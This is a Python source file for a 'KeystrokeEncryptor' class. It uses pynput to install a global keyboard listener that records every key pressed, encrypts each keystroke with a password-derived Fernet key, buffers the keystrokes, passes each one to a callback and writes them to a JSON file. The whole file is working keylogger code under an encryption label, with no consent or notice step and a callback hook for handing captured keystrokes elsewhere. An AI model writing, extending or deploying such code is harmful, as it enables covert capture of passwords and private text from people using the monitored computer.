from pynput import keyboard
from cryptography.fernet import Fernet
import base64
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
import os
import json
from typing import Optional, Callable
import time

class KeystrokeEncryptor:
    def __init__(self, password: str = None):
        self.key = None
        self.fernet = None
        self.listener = None
        self.is_encrypting = False
        self.encrypted_buffer = []
        self.callback: Optional[Callable] = None
        
        if password:
            self.setup_encryption(password)

    def setup_encryption(self, password: str):
        """Set up encryption with the given password."""
        # Generate a salt
        salt = os.urandom(16)
        
        # Generate key using PBKDF2
        kdf = PBKDF2HMAC(
            algorithm=hashes.SHA256(),
            length=32,
            salt=salt,
            iterations=100000,
        )
        key = base64.urlsafe_b64encode(kdf.derive(password.encode()))
        
        # Save salt for later use
        with open('encryption_salt.bin', 'wb') as f:
            f.write(salt)
        
        self.key = key
        self.fernet = Fernet(key)

    def start_encryption(self, callback: Callable = None):
        """Start listening for and encrypting keystrokes."""
        if not self.fernet:
            raise ValueError("Encryption not set up. Call setup_encryption first.")
        
        self.is_encrypting = True
        self.callback = callback
        self.listener = keyboard.Listener(on_press=self._on_press)
        self.listener.start()

    def stop_encryption(self):
        """Stop encrypting keystrokes."""
        self.is_encrypting = False
        if self.listener:
            self.listener.stop()
            self.listener = None

    def _on_press(self, key):
        """Handle key press events."""
        if not self.is_encrypting:
            return

        try:
            # Get the character representation of the key
            if hasattr(key, 'char'):
                char = key.char
            else:
                char = str(key)

            # Encrypt the character
            encrypted = self.fernet.encrypt(char.encode())
            self.encrypted_buffer.append(encrypted)

            # If we have a callback, send the encrypted data
            if self.callback:
                self.callback(encrypted)

        except Exception as e:
            print(f"Encryption error: {e}")

    def decrypt_data(self, encrypted_data: bytes) -> str:
        """Decrypt previously encrypted data."""
        if not self.fernet:
            raise ValueError("Encryption not set up. Call setup_encryption first.")
        
        try:
            decrypted = self.fernet.decrypt(encrypted_data)
            return decrypted.decode()
        except Exception as e:
            print(f"Decryption error: {e}")
            return ""

    def get_encrypted_buffer(self) -> list:
        """Get the current encrypted buffer."""
        return self.encrypted_buffer.copy()

    def clear_buffer(self):
        """Clear the encrypted buffer."""
        self.encrypted_buffer.clear()

    def save_encrypted_data(self, filename: str = "encrypted_keystrokes.json"):
        """Save encrypted data to a file."""
        try:
            data = {
                "encrypted_data": [base64.b64encode(x).decode() for x in self.encrypted_buffer],
                "timestamp": time.time()
            }
            with open(filename, 'w') as f:
                json.dump(data, f)
        except Exception as e:
            print(f"Error saving encrypted data: {e}") 